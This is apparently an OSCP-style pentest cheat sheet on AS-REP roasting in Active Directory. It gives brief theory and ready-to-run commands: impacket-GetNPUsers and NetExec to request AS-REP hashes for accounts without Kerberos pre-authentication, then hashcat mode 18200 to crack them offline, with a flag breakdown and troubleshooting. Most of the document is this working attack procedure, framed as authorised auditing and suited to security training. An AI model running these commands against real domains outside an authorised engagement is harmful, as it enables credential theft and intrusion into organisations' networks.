# AS-REP Roasting

## Objective
Identify domain accounts that do not require Kerberos pre-authentication and request crackable AS-REP material for offline password auditing.

## Minimal theory
Normally, a client proves knowledge of its password-derived key before the KDC returns an AS-REP. If the account has the pre-authentication requirement disabled, an unauthenticated requester may obtain material that can be tested offline.

## Prerequisites
- Domain name and DC IP.
- A list of candidate domain usernames, or permission to enumerate users.
- Network access to Kerberos (TCP/UDP 88).

## Enumeration

**Kali / Linux**
```bash
# Find accounts that do not require Kerberos pre-authentication.
impacket-GetNPUsers __DOMAIN_FQDN__/ -dc-ip __DC_IP__ -usersfile __USER_LIST_FILE__ -format hashcat -outputfile asrep.hashes
```

Alternative with NetExec:
```bash
# Enumerate AS-REP roastable users using a supplied user list.
nxc ldap __DC_IP__ -d '__DOMAIN_FQDN__' -u '__USERNAME__' -p '__PASSWORD__' --asreproast asrep.hashes
```

## Offline password auditing

```bash
# Identify the Hashcat mode supported by the captured hash format.
hashcat --example-hashes | less
# Run an offline dictionary audit for Kerberos 5 AS-REP etype 23 hashes.
hashcat -m 18200 asrep.hashes __WORDLIST__
# Show any recovered plaintext values.
hashcat -m 18200 asrep.hashes --show
```

## Command breakdown
- `impacket-GetNPUsers`: Impacket script for requesting AS-REP responses for accounts without pre-authentication.
- `-dc-ip`: DC IP address.
- `-usersfile`: Candidate usernames, one per line.
- `-format hashcat`: Outputs a format intended for Hashcat.
- `-outputfile`: Writes captured hashes to a file.
- `--asreproast`: NetExec LDAP option to save roastable account material.
- `hashcat -m 18200`: Hashcat mode for Kerberos 5 AS-REP etype 23.
- `__WORDLIST__`: Path to a wordlist. Replace with a local file path.

## Verification
A captured hash is not a cracked password. Hashcat's `--show` displays recovered values only. Validate any recovered credential against an in-scope service and record the exact account.

## Troubleshooting
- **No users found**: check username spelling, domain and whether the account list is valid.
- **KDC_ERR_PREAUTH_REQUIRED**: expected for accounts requiring pre-authentication; it is not roastable through this path.
- **Hashcat separator/format error**: ensure the output format matches the selected mode and that the file contains no extra prompt text.
- **No password recovered**: the password may not be in the wordlist or may be sufficiently strong.

## OSCP notes
This is a high-value unauthenticated check. The attack depends on an account setting, not on having a valid domain password. Do not confuse AS-REP roasting with Kerberoasting.

## References
- https://github.com/fortra/impacket
- https://hashcat.net/wiki/doku.php?id=example_hashes
